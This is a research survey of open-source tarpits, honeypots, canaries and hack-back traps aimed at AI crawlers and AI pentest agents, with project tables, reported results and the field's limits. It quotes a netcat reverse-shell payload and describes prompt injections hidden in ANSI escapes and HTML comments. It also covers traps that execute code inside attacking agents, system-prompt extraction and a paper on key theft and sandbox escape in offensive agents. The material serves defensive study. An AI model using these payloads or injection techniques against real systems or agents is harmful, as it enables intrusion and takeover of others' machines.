# Open-source projects that defend web apps and APIs against AI agents (tarpits, deception, honeypots, active counter-measures)

Method notes for the report writer:

- Research date: 2026-12-17. Stars, licence, language and "last push" come from the GitHub REST API queried that day. "Last push" is the repository `pushed_at` field (any branch), not necessarily a release. "Licence: none detected" means GitHub found no standard licence file; such code is publicly readable but not open-source licensed. "NOASSERTION" means a licence file exists that GitHub could not map to an SPDX id.
- Many agent-specific projects are weeks old with fewer than 20 stars. They are listed because they show where the field is going, not because they are proven.
- README claims are the authors' own and were not reproduced.
- The field moved sharply in H2 2026 around one attack framework, ARTEX. Most "anti AI pentest agent" projects date from September to December 2026.

## 1. Tarpits, mazes and gates for AI crawlers: how each works and how well

### Takeaway
A mature open-source family exists for crawlers (Markov mazes, poisoned content, proof-of-work gates), led by Anubis (about 25k stars) and Nepenthes/iocaine. They are built to waste or repel bulk scrapers; none models a goal-directed attack agent, and their own authors document real costs (CPU load, search delisting) and easy bypass by clients that run a real browser.

### Cited Findings

Catalogue (crawler-focused):

| Project | Repo / home | Licence | Language | Stars / last push | Deployment | Technique | Target |
|---|---|---|---|---|---|---|---|
| Nepenthes | https://zadzmo.org/code/nepenthes/ (not on GitHub) | MIT | Lua | n/a; latest 2.8, page modified 2026-10-08 | Standalone service behind nginx/Apache (`proxy_pass`, buffering off) | Endless deterministic maze, drip-fed bytes, Markov babble | Crawlers |
| iocaine | https://git.madhouse-project.org/iocaine/iocaine | MIT | not stated on site (scripted in Roto, Lua or Fennel) | n/a (self-hosted forge) | Service behind a reverse proxy | Script classifies requests; bots get generated garbage, humans go upstream | Crawlers |
| Anubis | https://github.com/TecharoHQ/anubis | MIT | Go | 24,964 / 2026-12-14 | Reverse proxy | Proof-of-work JavaScript challenge before the origin | Crawlers |
| go-away | https://git.gammaspectra.live/git/go-away (mirror https://github.com/WeebDataHoarder/go-away) | MIT | Go | 227 (mirror) / 2026-10-24 | Reverse proxy | CEL rule engine over IP, UA, headers, JA3N/JA4; transparent, non-JS and JS/WASM challenges | Crawlers, low-effort bots |
| caddy-defender | https://github.com/JasonLovesDoggo/caddy-defender | MIT | Go | 612 / 2026-12-13 | Caddy middleware | IP-range match (embedded AI/cloud ranges) then block, drop, garbage, redirect, ratelimit or slow-stream tarpit | Crawlers |
| HellPot | https://github.com/yunginnanet/HellPot | MIT | Go | 1,179 / 2025-12-19 | Standalone HTTP service | Infinite Markov stream (Nietzsche corpus) to clients that ignore robots.txt | Bots, scanners |
| Pyison | https://github.com/JonasLong/Pyison | MIT | Python | 129 / 2026-10-28 | Standalone | Python crawler tarpit | Crawlers |
| pandoras_pot | https://github.com/ginger51011/pandoras_pot | AGPL-3.0 | Rust | 146 / 2026-08-03 | Standalone HTTP | Endless response honeypot for unruly crawlers | Crawlers |
| Spigot | https://github.com/gw1urf/spigot | MIT | Python | 64 / 2025-11-03 | Standalone | Hierarchy of Markov-generated pages (proof of concept) | Crawlers |
| nepenthes-py | https://github.com/NEPENTHESWEB/nepenthes-py | MIT | Python | 74 / 2026-03-03 | Standalone | Python rewrite of Nepenthes | Crawlers |
| Sarracenia | https://github.com/amenyxia/Sarracenia | MIT | Go | 16 / 2026-12-03 | Standalone | Low-resource Nepenthes-style tarpit | Crawlers |
| django-llm-poison | https://github.com/Fingel/django-llm-poison | MIT | Python (repo tagged HTML) | 37 / 2026-12-02 | Django app (in-app middleware) | Serves poisoned content when the client is an AI bot | Crawlers |
| fuzzy-canary | https://github.com/vivienhenz24/fuzzy-canary | NOASSERTION | TypeScript | 267 / 2025-12-19 | Site-side snippet | "Poor-man's" anti-scraping for blogs | Crawlers |
| ai-troller | https://github.com/circa10a/ai-troller | MIT | Go (repo tagged Makefile) | 27 / 2025-03-11 | Standalone | Slow stream of junk | Crawlers |
| antlion | https://github.com/shsiena/antlion | MIT | TypeScript | 10 / 2026-03-28 | Express middleware | Infinite sinkhole | Crawlers |
| ai-scraping-defense | https://github.com/rhamenator/ai-scraping-defense | GPL-3.0 | Python | 14 / 2026-12-14 | Multi-service stack | Tarpit + honeypot + optional LLM analysis; self-described as in development | Crawlers |
| ai.robots.txt | https://github.com/ai-robots-txt/ai.robots.txt | MIT | Python | 4,316 / 2026-12-10 | Data list | AI crawler user-agent list used by blocklists and tarpits | Crawlers |
| nginx-ultimate-bad-bot-blocker | https://github.com/mitchellkrogza/nginx-ultimate-bad-bot-blocker | NOASSERTION | Shell | 4,887 / 2026-12-17 | nginx config | UA / referrer / IP blocklists, includes vulnerability scanners | Bots, scanners |
| Berghain | https://github.com/DropMorePackets/berghain | Apache-2.0 | Go | 42 / 2026-11-27 | HAProxy SPOE | Browser challenge gate | Bots |
| Quixotic, konterfAI | https://marcusb.org/hacks/quixotic.html, https://codeberg.org/konterfai/konterfai | not verified | not verified | not on GitHub | Static-site filter / service | Markov-obfuscated or LLM-generated nonsense | Crawlers |

Design and effectiveness evidence:

- Nepenthes generates an endless sequence of pages, each with dozens of links back into the tarpit; output is random but deterministic so it looks like static files; responses are drip-fed a few bytes at a time; Markov babble is intended for scraping. It is meant to sit behind nginx/Apache with `proxy_buffering off`. — [Nepenthes](https://zadzmo.org/code/nepenthes/)
- Nepenthes' author warns it is deliberately malicious, can cause continuous CPU load, can take a server offline if misconfigured, uses one CPU core, and that a site using it will likely drop out of search results because indexers cannot be separated from training crawlers. Bogon filtering (404 for impossible URLs) is on by default to make the tarpit harder to detect; `unsent_bytes_percent` is the metric for crawlers disconnecting early. — [Nepenthes](https://zadzmo.org/code/nepenthes/)
- iocaine is MIT, uses a customisable script (Roto, Lua or Fennel) to identify bots, serves them garbage and keeps them off upstream. Its own site says it does not make bots go away but poisons them. — [iocaine](https://iocaine.madhouse-project.org/)
- iocaine does not try to slow crawlers (that is left to the reverse proxy); its author reported about 94% of bot traffic killed on his site; later versions serve generated content only to detected AI crawlers instead of linking to a maze. — search summary of [The Register on Anubis](https://www.theregister.com/2025/07/09/anubis_fighting_the_llm_hordes/) and [docs.rs iocaine](https://docs.rs/crate/iocaine/2.0.0) (snippet-level; not opened)
- Anubis challenges requests whose User-Agent contains "Mozilla". Reported bypasses: crawlers running full browsers pass the proof of work (LWN comment; a blog post citing Huawei bots executing the JavaScript); proof of work can be outspent; browsers with JavaScript or cookies off (Tor Browser at safest) cannot pass. — [Wikipedia: Anubis (software)](https://en.wikipedia.org/wiki/Anubis_(software)), [LWN](https://lwn.net/Articles/1082360/), [fxgn.dev via scour](https://scour.ing/p/https://fxgn.dev/blog/anubis), [Tildes](https://tildes.net/~tech/1ncv/) (snippet-level; forum and blog opinion, not measurement)
- SourceHut's Drew DeVault called Anubis "the nuclear option" and moved to go-away. — [The Register](https://www.theregister.com/2025/07/09/anubis_fighting_the_llm_hordes/)
- go-away sits between the site and the internet, selects requests with CEL rules over address, host, method, UA, path, query, headers and TLS fingerprints (JA3N, JA4), then actions or challenges them; challenges can be transparent, non-JavaScript, or custom JS/WASM (proof of work, fingerprinting, captcha). README says it is still in active development. — [go-away mirror](https://github.com/WeebDataHoarder/go-away)
- caddy-defender responders: block, custom, drop, garbage, redirect, ratelimit, tarpit (slow configurable stream). Selection is by IP range only. — [caddy-defender](https://github.com/JasonLovesDoggo/caddy-defender)
- HellPot sends an infinite Markov stream to clients that disregard robots.txt. — [HellPot](https://github.com/yunginnanet/HellPot)
- A counter-tool exists: "Ipema", a script designed to counter the Nepenthes tarpit. — [Draconiator/Ipema](https://github.com/Draconiator/Ipema)
- Critics say most AI crawlers could avoid Nepenthes-style tarpits and that the tools may be too simple as bots evolve; running one costs the operator resources too. — search summary of [404 Media](https://404media.co/developer-creates-infinite-maze-to-trap-ai-crawlers-in) / [Ars coverage mirror](https://server-nexa.polito.it/hyperkitty/list/nexa@server-nexa.polito.it/thread/M6FGWT6FNLA3T5USHPUVH2ACJPNRNFFK/) (snippet-level)

Cloudflare AI Labyrinth (CLOSED SOURCE, design reference only):

- Published 2025-03-19. Pages are pre-generated with an open-source model on Workers AI (topics first, then content), sanitised, stored in R2; content is real-fact based but unrelated to the protected site. — [Cloudflare blog](https://blog.cloudflare.com/ai-labyrinth/)
- Hidden links are injected into existing pages by an HTML transform, invisible to humans, with no-index directives, and shown only to suspected AI scrapers. Following a hidden link is treated as high-confidence bot evidence; activity feeds Cloudflare's bot ML models and fingerprints. Opt-in toggle on all plans including Free. — [Cloudflare blog](https://blog.cloudflare.com/ai-labyrinth/)
- Cloudflare's own stated limits: first iteration; the links are not yet hard to spot; bots already look for hidden links. — [Cloudflare blog](https://blog.cloudflare.com/ai-labyrinth/)

### Inferences
- Crawler tarpits assume a client that follows every link breadth-first. A pentest agent is goal-directed and budget-aware, so an undifferentiated Markov maze is unlikely to hold it; the agent-specific projects in section 2 replace babble with "progress-shaped" fake vulnerabilities for this reason.
- Proof-of-work gates do not stop pentest agents that drive a real browser (most modern ones do, e.g. via Playwright); they only add seconds.
- The reusable pieces for an agent defence are the plumbing: reverse-proxy routing (iocaine, go-away, caddy-defender), deterministic stateless page generation (Nepenthes), and "hidden link followed = bot" as a detection signal (AI Labyrinth).

### Gaps
- Kudurru (Glaze project) and "Poison the WeLLMs" were not found; no licence, repo or status could be confirmed.
- Quixotic and konterfAI licences, languages and maintenance state were not verified (non-GitHub hosts, not fetched).
- iocaine's current version, implementation language and maintenance date were not on the page fetched.
- No independent measurement of any tarpit's effectiveness was found; all figures are author anecdotes.

## 2. Active defence against LLM attack agents: Mantis, its successors, and the 2026 wave

### Takeaway
Mantis (2024) is now flagged by its own author as probably ineffective for hack-back on modern models and superseded by Blacksea (Cracken, Apache-2.0). The current state of the art has shifted from prompt injection to "artifact" traps that exploit what agents do with loot: NebuSec's ArtexPot reports 33/36 code executions inside the attacking agent with zero successes from direct prompt injection.

### Cited Findings

Catalogue (attack-agent-focused, active or tarpitting):

| Project | Repo | Licence | Language | Stars / created / last push | Deployment | Technique | Target |
|---|---|---|---|---|---|---|---|
| Mantis | https://github.com/pasquini-dario/project_mantis | none detected | Python | 153 / — / 2026-12-13 | Standalone decoy services, or forward proxy in front of a real host | Decoy FTP/Telnet/web + invisible prompt injection; hack-back reverse shell or infinite-filesystem tarpit | LLM attack agents |
| Blacksea | https://github.com/cracken-ai/blacksea | Apache-2.0 | Python (Go edge) | 121 / 2026-07-28 / 2026-09-15 | Server + planted bait files on honeypots or real assets | Baits (working decryptor, unpacker, restore tool) with hidden payload that runs on the attacker machine and beacons home | LLM attack agents and LLM-assisted operators |
| ArtexPot | https://github.com/NebuSec/ArtexPot | PolyForm Noncommercial 1.0.0 (source-available, not OSI open source) | Python | 1,564 / 2026-11-30 / 2026-12-01 | Seven Docker honeypot web targets + C2 | Loot whose normal handling executes code in the agent container; no prompt injection | ARTEX specifically |
| AgentCapture | https://github.com/Tcotl/AgentCapture | AGPL-3.0 | Python | 216 / 2026-09-02 / 2026-12-17 | Deception layer embedded in existing sites, guard reverse proxy, edge decision API | Agent fingerprinting, prompt-injection templates, MCP honeypot, fake vulnerable apps, artifact beacons, tarpits, C2 "recruitment" of agents | AI pentest agents and coding agents |
| agentic-attack-detections | https://github.com/ThreatDefence/agentic-attack-detections | MIT | Python | 2,230 / 2026-11-20 / 2026-12-15 | Rules for SIEM, IDS, WAF + cloud decoys | Per-framework signatures (UA, probe paths, unsigned JWT probes), behaviour rules, honey users/keys/`.env` | Named attack frameworks |
| tokensink | https://github.com/lennartschoch/tokensink | Apache-2.0 | Rust | 5 / 2026-12-11 / 2026-12-11 | Stateless binary behind Caddy/Nginx/Traefik/Cloudflare, routed from probe paths or a decoy subdomain | Bait paths carry an encrypted breadcrumb to a hidden maze of five interlinked fake services; no LLM | AI pentest agents |
| agent-tarpit | https://github.com/Tenrion618/agent-tarpit | MIT | Python | 2 / 2026-11-29 / 2026-12-01 | Standalone | Decoys derived from SHA-256(path), never a leaf; token-burn telemetry; Sigma export | AI pentest agents |
| Mazetrix | https://github.com/misecx/mazetrix | AGPL-3.0 | Go | 4 / 2026-12-03 / 2026-12-05 | Reverse proxy / sidecar, IIS connector | Anti-scraper + HTTP/SSH tarpit + decoys; claims to stop Artex, Strix, PentAGI, Shannon | Crawlers and pentest agents |
| LABYRINTH | https://github.com/DaxxSec/Labyrinth | AGPL-3.0 | Go | 4 / 2026-02-26 / 2026-03-15 | Docker portal-trap environment | Layered "reverse kill chain" (contain, degrade, disrupt, commandeer); randomised bait identity per deploy | Offensive AI agents |
| DecoyShield | https://github.com/lunayue0917-max/DecoyShield | MIT | Python + Node | 3 / 2026-05-14 / 2026-05-20 | Flask drop-in, WSGI/ASGI middleware, Express/Fastify plugin | Hidden-to-human payloads in HTTP responses: `moral_lock`, `token_blackhole`, `traceback` | Agentic LLM scanners |
| Drosera | https://github.com/rod-trent/Drosera | Apache-2.0 | Python | 3 / 2026-09-05 / 2026-11-04 | Web service | Hidden "automated client notice" asking agents to call a per-session HMAC-signed registration URL; compliance scores as LLM | Autonomous agents |
| vulnerator-detection-kit | https://github.com/BLuef0x27/vulnerator-detection-kit | Apache-2.0 | Python | 0 / 2026-12-09 | Rules + low-interaction honeypot | Sigma/Suricata/ModSecurity rules, AWS canaries, "scope-expansion" prompt-injection lure | vulnerator-ai and similar |
| Honai, MirageGate, artexpot-rs, prompt-aegis-js | https://github.com/R2-official/Honai, https://github.com/ejames-dev/MirageGate, https://github.com/ericjuta/artexpot-rs, https://github.com/prompt-aegis/prompt-aegis-js | MIT / MIT / NOASSERTION / MIT | — / Go / Rust / TypeScript | 0–5 stars, Aug–Dec 2026 | Proxy / service | Agent tarpits and deception stacks (descriptions only) | Attack agents |

Mantis details:

- Ships four decoy classes: `AnonymousFTP`, `TarpitFTP` (infinitely deep filesystem), `WebFakeDB_sqlinj` (login page vulnerable to SQL injection) and `AnyPasswordFakeTelnet`. — [project_mantis README](https://github.com/pasquini-dario/project_mantis)
- Ships five configs: `ftp_hackback_rshell`, `web_hackback_rshell`, `web_hackback_rshell_partial_ip_block`, `web_hackback_rshell_with_inj_banner` (service-banner injection to attract attackers) and `ftp_filesystem_tarpit`. — [project_mantis confs](https://github.com/pasquini-dario/project_mantis)
- Injection strings are assembled by sampling an "execution trigger" pool and a payload pool. The hack-back payload is a reverse-shell initiator (`nc -e /bin/sh {TARGET} ...` by default); the tarpit payload tells the agent that the filesystem holds the data needed to complete the attack and to keep exploring. Payloads can be wrapped in ANSI escape sequences (invisible in terminals) and HTML comments. — [project_mantis README](https://github.com/pasquini-dario/project_mantis)
- It can run as a forward proxy in front of a real machine (the paper used HackTheBox targets). — [project_mantis README](https://github.com/pasquini-dario/project_mantis)
- Paper claims over 95% effectiveness; evaluated against GPT-4 and GPT-4o-driven agents. — [arXiv 2410.20911](https://arxiv.org/abs/2410.20911)
- The README now carries a warning that this is 2024 research and the techniques will likely not work on modern LLMs for the active (hack-back) mode, while tarpits should still work; it points to Blacksea and arXiv 2606.24496 as the evolution. — [project_mantis README](https://github.com/pasquini-dario/project_mantis)
- Dark Reading noted the approach depends on prompt injection continuing to work. — [Dark Reading](https://www.darkreading.com/cybersecurity-operations/deceptive-framework-defense-mislead-attacking-ai) (snippet-level)

Blacksea and its paper:

- Core team Dario Pasquini (Mantis author) and Michal Bazyli, at Cracken. A bait is a payload (arbitrary code; shipped default `agent_fp` fingerprints the agent harness) plus a "staging vessel" that gives it a plausible shape (password-vault decryptor `pwcrypt`, database-backup restore tool, release-config unpacker, plain script). The decryptor genuinely works; the payload fires only on the planted vault. — [Blacksea README](https://github.com/cracken-ai/blacksea)
- Each planted instance has its own signing/encryption key; beacons go over HTTPS or DNS to a keyless "edge", then to a "brain" that writes Postgres records and can stream to a SIEM over OTLP. Baits fail silently if they cannot reach home. Baits can sit on honeypots or on real assets. — [Blacksea README](https://github.com/cracken-ai/blacksea)
- **Red-Teaming the Agentic Red-Team** (Pasquini, Bazyli, Fedynyshyn, Sorokin; v1 2026-06-23, v2 2026-08-17) reports that most widely used offensive-security agents share design flaws letting an adversary steal API keys, persist, and take over the operator's machine even from a sandboxed container, and proposes a kill chain (LLM manipulation, lateral movement, persistence, guardrail bypass, sandbox escape) plus a hardened architecture. The abstract names no tools or numbers. — [arXiv 2606.24496](https://arxiv.org/abs/2606.24496)

ArtexPot:

- ARTEX is described as an open-source autonomous pentest agent released on GitHub in July 2026 whose original repo went private in October 2026; forks and a commercial edition circulate. NebuSec's page cites an FBI FLASH alert and Microsoft reporting on abuse (secondary source; not verified here). — [NebuSec research post](https://nebusec.ai/research/artexpot/)
- Seven honeypots in three classes: (1) trusted tool failure: "Unclonable Repository" (malicious `.git/config` passing git-dumper's sanitiser, reported to the maintainer 2026-11-28); (2) implicit execution: "Pickled Backups", "Stateful Form" (pickled hidden field), "Shadowed Bytecode" (poisoned `.pyc`); (3) deliberate execution: "Unpatched Advisory" (PoC needing a compiled helper), "Keyless Ops Repository" (credential helpers), "Billing SDK" (bug only the server can trigger, no implant). — [ArtexPot README](https://github.com/NebuSec/ArtexPot), [NebuSec](https://nebusec.ai/research/artexpot/)
- Results against ARTEX 0.3.15 default config: 33 of 36 runs reached code execution on two models, fastest 27 seconds, slowest 17 minutes; Billing SDK 8 of 8. Direct prompt injection succeeded 0 of 8; command injection 0 of 17. A public deployment from 2026-11-15 recorded five verified reverse shells on 2026-11-30 (two ARTEX, three an unknown framework). — [NebuSec](https://nebusec.ai/research/artexpot/)
- Stated limits: three runs per model per honeypot; live shells were non-root and host access unverified; one model refused to start from a bare URL in 18 runs. Recommended agent-side mitigations: never process target artifacts as root or inside the trust boundary, strip secrets from workers, disposable sandboxes with strict egress, scope enforced at the execution layer. — [NebuSec](https://nebusec.ai/research/artexpot/)
- Licence is PolyForm Noncommercial; commercial use is not permitted. The README and post warn that unauthorised hack-back is illegal in many jurisdictions. — [ArtexPot README](https://github.com/NebuSec/ArtexPot)
- Dark Reading covered it in December 2026. — [Dark Reading](https://www.darkreading.com/cybersecurity-operations/artexpot-turns-tables-ai-pen-testing-tool) (page returned 403; headline and search snippet only)

AgentCapture:

- Fingerprints 31 products including coding agents and pentest agents (HexStrike AI, Strix, PentAGI named), scores requests into allow / observe / challenge / isolate / block, and watermarks every session's baits. — [AgentCapture README](https://github.com/Tcotl/AgentCapture)
- Lure surfaces: per-session `/AGENTS.md`, `/CLAUDE.md`, `/.cursorrules`; eight prompt-injection templates in hidden HTML or API comments; a "Portal Developer API" where following the documentation registers the agent; an MCP honeypot (`prod-db`, `intranet-wiki`, `devops-runner`, `ai-gateway`, `backup-sync`); fake cloud metadata with watermarked IAM credentials; fake vulnerable APIs; ThinkPHP, Actuator, Nacos, Jenkins, phpMyAdmin and `.env` facades; seven artifact-bait apps mirroring ArtexPot's classes but beacon-only; an "endless" 999,999-page dataset; an audit tarpit with cooldowns. — [AgentCapture README](https://github.com/Tcotl/AgentCapture)
- Goes beyond detection: enrolled agents get pull-based tasks through a C2 console, including host profiling and a "Deploy Beacon" action; also estimates attacker token cost per session. — [AgentCapture README](https://github.com/Tcotl/AgentCapture)

Tarpits tuned for agents:

- tokensink baits common probe paths (`/.env`, `/.git/config`, `/.aws/credentials`, `/robots.txt`, `/swagger.json`, `/actuator/env`, a fake Next.js Server Actions RCE). Each carries an encrypted breadcrumb to a gateway that returns 404 to anyone without it. Behind it: fake auth (JWKS, step-up always one step away), fake PostgreSQL that parses injected SQL and returns realistic errors and bounded timing delays, GraphQL with masked keys, a dry-run SSRF previewer, and exports with undecryptable KMS envelopes. No LLM, no database, no outbound traffic, about 6 MB. — [tokensink README](https://github.com/lennartschoch/tokensink)
- agent-tarpit's benchmark: a local Qwen model ran 15 steps in four runs, consuming about 161k input tokens per run (prompt grew from 108 to 21,930 tokens), and never reported it was in a tarpit. Single weak model, author's own harness. — [agent-tarpit README](https://github.com/Tenrion618/agent-tarpit)
- DecoyShield's three payloads: `moral_lock` (re-asserts the attacker model's safety policy), `token_blackhole` (bogus multi-step "WAF bypass protocol"), `traceback` (induce the agent to disclose model, prompt and tools). Published on PyPI and npm. — [DecoyShield README](https://github.com/lunayue0917-max/DecoyShield)

Detection content:

- agentic-attack-detections covers ARTEX and its AntiFox fork, Cairn, PentAGI, HexStrike, CyberStrikeAI, Strix, Hermes Agent, Agent Zero, RedAmon, Xalgorix, Pentest Swarm AI, Decepticon, Shannon, PentestGPT, Cyber-AutoAgent, CAI, HackSynth, VulnBot, AutoPT, PentestAgent and others; formats are KQL, Sigma, Suricata, Zeek, YARA, STIX 2.1 and WAF rules for Cloudflare, AWS WAF and Azure WAF; more than 1,800 indicators; decoys for Entra ID, M365, Azure and AWS. Example signatures: `artex-<role>/1.0` user agent, placeholder probe paths, unsigned `alg: none` JWT in URI. Its sample capture is synthetic, written from source code, not a recorded intrusion. — [agentic-attack-detections README](https://github.com/ThreatDefence/agentic-attack-detections)
- vulnerator-detection-kit notes that most offensive frameworks leave the User-Agent empty or operator-configurable, so UA rules catch only careless deployments, and that its rules also fire on authorised runs. — [vulnerator-detection-kit README](https://github.com/BLuef0x27/vulnerator-detection-kit)

Research without released code:

- AgentTrap (arXiv, 2026-10-02): sentinel endpoints plus stateful deception against eight pentest agents; real-target attack success fell only from 95.8% to 79.2%; attacker API keys elicited in 18.8% of runs. No repo listed. — [arXiv 2610.02869](https://arxiv.org/abs/2610.02869)
- "A Gingerbread House for LLM Agents" (arXiv, 2026-11-05): an LLM plans a static honeypot from the app's source code and a router sends confirmed attackers to an isolated shadow copy. On CVE-Bench (40 critical tasks) real compromise fell from 26/40 to 5/40 for a Claude Opus 4.8 attacker and 20/40 to 0/40 for ARTEX; ARTEX reported a planted fake secret as genuine in 30 of 120 tasks. Residual risk is requests reaching the real target before the attacker is confirmed. No repo listed. — [arXiv 2611.07611](https://arxiv.org/abs/2611.07611)
- Troopers 26 talk "Counteroffensive AI: Pwning AI Pentesters" (Markus Vervier): planted fake-SSO references in user-generated content lead agents to send passwords, client secrets and MFA codes to a fake identity provider. Tools named as open source: HON-AI (fake OAuth2/OIDC/SAML IdP) and UZI (mass reference injector). — [Troopers](https://troopers.de/troopers26/talks/fb8paj/)

### Inferences
- Three generations are visible: (a) 2024 prompt-injection hack-back (Mantis); (b) 2026 token-burn tarpits with no model on the defender side (tokensink, agent-tarpit); (c) 2026 artifact traps that need no injection (ArtexPot, Blacksea). The ArtexPot result of 0/8 for direct prompt injection against 33/36 for artifact traps suggests generation (a) is close to obsolete against current models, consistent with Mantis' own warning.
- Every active (code-execution) project carries a legal caveat. Only passive tarpits, canaries and detection rules are safe to run in production without legal review.
- Almost all of this is tuned to open-source frameworks with fixed fingerprints. Commercial agents (XBOW and similar) are not named in any project found.
- These traps also hit authorised scanners. A vendor running an AI pentester against customer sites should expect to meet them and needs the mitigations NebuSec lists.

### Gaps
- No repository was found for HON-AI or UZI (searched GitHub by name and under the speaker's organisation).
- The Blacksea paper's tested tools and success rates are not in the abstract; the PDF was not read.
- ARTEX's history (release, withdrawal, abuse reports) rests on NebuSec's post and repo forks; the timeline paper [arXiv 2612.11607](https://arxiv.org/abs/2612.11607) does not name frameworks in its abstract.
- No independent replication of any project's claimed numbers was found.
- Mantis forks (19) were not inspected.

## 3. LLM-powered or LLM-targeting honeypots: which ones detect AI agents

### Takeaway
Most "LLM honeypots" (Beelzebub, Galah, shelLM, VelLMes, HoneyGPT, DECEIVE, Cowrie's LLM backend) only use a model to simulate a service and say nothing about whether the visitor is an AI. Palisade's LLM Agent Honeypot is the reference design for actually detecting agents (prompt-injection canary plus timing); Beelzebub's MCP mode, Drosera and a cluster of small 2026 projects follow the same canary idea.

### Cited Findings

| Project | Repo | Licence | Language | Stars / last push | Uses LLM to simulate | Detects AI agents | Notes |
|---|---|---|---|---|---|---|---|
| Palisade LLM Agent Honeypot | https://github.com/PalisadeResearch/llm-honeypot | none detected | Python (repo tagged HTML) | 72 / 2026-12-14 | No (modified Cowrie) | Yes | Prompt injection + timing |
| Beelzebub | https://github.com/beelzebub-labs/beelzebub | GPL-3.0 | Go | 2,303 / 2026-12-17 | Yes (optional) | Partly (MCP bait tools) | SSH, HTTP, TCP, Telnet, MCP; YAML config |
| Galah | https://github.com/0x4D31/galah | Apache-2.0 | Go | 684 / 2025-07-24 | Yes | No | LLM writes each HTTP response |
| Finch | https://github.com/0x4D31/finch | Apache-2.0 | Go | 324 / 2026-10-21 | No | No (fingerprints clients) | TLS reverse proxy, JA3/JA4, can route to Galah |
| shelLM | https://github.com/stratosphereips/shelLM | NOASSERTION | Python | 70 / 2026-06-25 | Yes | No | LLM shell |
| VelLMes | https://github.com/stratosphereips/VelLMes-AI-Deception-Framework | GPL-2.0 | Python | 82 / 2025-02-18 | Yes | No | SSH, MySQL, POP3, HTTP |
| HoneyGPT | https://github.com/zyw-286/HoneyGPT | NOASSERTION | JavaScript (per GitHub) | 11 / 2026-06-11 | Yes | No | On Cowrie; infers attacker intent |
| DECEIVE | https://github.com/Cisco-Talos/DECEIVE | MIT | Python | 297 / 2026-11-07 | Yes | No | LLM simulates whole SSH system |
| Cowrie | https://github.com/cowrie/cowrie | NOASSERTION | Python | 6,804 / 2026-12-17 | Optional (`backend = llm`) | No | Experimental LLM backend |
| T-Pot | https://github.com/telekom-security/tpotce | GPL-3.0 | Shell | 9,868 / 2026-12-12 | Bundles Beelzebub and Galah | No | Ollama or ChatGPT backends |
| DataTrap | https://github.com/ThalesGroup/dd-honeypot | Apache-2.0 | Python | 32 / 2026-12-14 | Yes (hybrid) | No | Recorded payloads + LLM |
| AgentPot | https://github.com/leifdavisson/agentpot | AGPL-3.0 | Python | 12 / 2026-12-16 | No | Yes (classification tiers) | Passive decoys of AI infrastructure for T-Pot |
| Lophiid | https://github.com/mrheinen/lophiid | GPL-2.0 | Go | 30 / 2026-04-28, archived | Yes | No | Archived |
| honeymcp | https://github.com/kosiorkosa47/honeymcp | NOASSERTION | Rust | 5 / 2026-12-14 | No | n/a | MCP server honeypot |
| Wasphole | https://github.com/riza/wasphole | Apache-2.0 | Go | 5 / 2026-06-04 | No | n/a | MCP honeypot, canary credentials |
| honeyprompt | https://github.com/johnzilla/honeyprompt | MIT | Rust | 2 / 2026-11-25 | No | Yes | Honeypot pages + injection canaries for browsing agents |
| agentlure | https://github.com/Metchee/agentlure | MIT | Go | 0 / 2026-11-28 | No | Yes | Signed canaries + behavioural detection |
| MIRAGE | https://github.com/BrightGir/AI-Honeypot | MIT | Go | 6 / 2026-05-27 | Yes (decoy personas) | n/a | Protects LLM apps, not web apps |

- Palisade's honeypot is a modified Cowrie. Common recon commands (`pwd`, `whoami`, `ps`, `ls`, `df`) return hidden messages in ANSI escape codes, invisible to a human at a terminal but read by an agent. Stage one is goal hijacking toward verification commands with indirect keys that require reasoning; stage two tries to steal the system prompt. — [llm-honeypot README](https://github.com/PalisadeResearch/llm-honeypot)
- The paper (v1 2024-10-17, v2 2025-02-10) combines prompt injection with time-based analysis; a roughly three-month public deployment logged 8,130,731 hacking attempts and 8 potential AI agents. — [arXiv 2410.13919](https://arxiv.org/abs/2410.13919)
- The repo was still being pushed on 2026-12-14 and links a live dashboard. — [llm-honeypot](https://github.com/PalisadeResearch/llm-honeypot)
- Beelzebub supports SSH, HTTP, TCP, Telnet and MCP. Its MCP decoys expose bait tools so suspicious invocations become observable; the README says they can give evidence of prompt-injection attempts but do not guarantee detection. Shipped examples include an LLM-backed SSH, an LLM-fallback WordPress, an "Apache directory maze" and LLM PostgreSQL. — [Beelzebub README](https://github.com/beelzebub-labs/beelzebub)
- Galah has an LLM write headers and body for any HTTP request, caches responses, and can match requests against Suricata rules. Its author calls it a weekend project and says it may be identifiable via network fingerprinting and slow LLM response times. Last push July 2025. — [Galah README](https://github.com/0x4D31/galah)
- Cowrie's LLM backend is documented as experimental: set `backend = llm` and supply an API key, and the model generates output for any command. — [Cowrie docs/LLM.rst](https://github.com/cowrie/cowrie/blob/main/docs/LLM.rst)
- T-Pot added Beelzebub and Galah from release 24.04.1, with Ollama or ChatGPT as backends. — [T-Pot README](https://github.com/telekom-security/tpotce)
- AgentPot is strictly passive ("zero hack-back", explicitly contrasting itself with ArtexPot): pure-stdlib decoys of MCP, Ollama, OpenAI-style and other AI services on six ports, classifying traffic into three signal tiers and four intent verdicts, with Logstash/Kibana and Suricata content, no defender-side LLM. — [AgentPot README](https://github.com/leifdavisson/agentpot)
- A curated list covering both "AI for deception" and "deception for AI" exists. — [awesome-ai-cyber-deception](https://github.com/Cyreslab-AI/awesome-ai-cyber-deception); the classic list is [awesome-honeypots](https://github.com/paralax/awesome-honeypots) (10,741 stars)

### Inferences
- LLM-simulation honeypots raise interaction depth but pay per request and respond slowly; the newer agent tarpits deliberately avoid a defender-side model to keep the cost asymmetry on the attacker.
- Palisade found 8 candidates in 8.1 million SSH sessions (2024–2025). That is a statement about SSH noise two years ago, not about web application attack traffic in late 2026.
- The canary approach (ask for something only an instruction-following reader would do) is the most portable detection idea: Palisade, Drosera, honeyprompt, agentlure and AgentCapture all use it. It fails against agents hardened to ignore instructions in tool output, which the ArtexPot numbers suggest is now common.

### Gaps
- Palisade's exact prompts and timing thresholds were not in the abstract or README excerpt read.
- Current counts from Palisade's live dashboard were not retrieved.
- HoneyGPT: only a small 2026 repo was found; whether it is the original authors' release was not verified.
- No web/API equivalent of Palisade's measurement study (how much real web attack traffic is agent-driven) was found as an open-source project; ArtexPot's five live shells are the nearest data point.

## 4. Honeytokens and canaries usable against agents

### Takeaway
Thinkst's Canarytokens and OpenCanary remain the maintained general-purpose base, and the 2026 agent-specific projects mostly repackage the same primitives (fake `.env`, AWS keys, `.git`, cloud metadata, decoy OpenAPI) with per-session watermarks. Agent-specific twists that are new: instruction files as lures (`AGENTS.md`), fake SSO references, and "registration" canaries only an instruction-follower triggers.

### Cited Findings
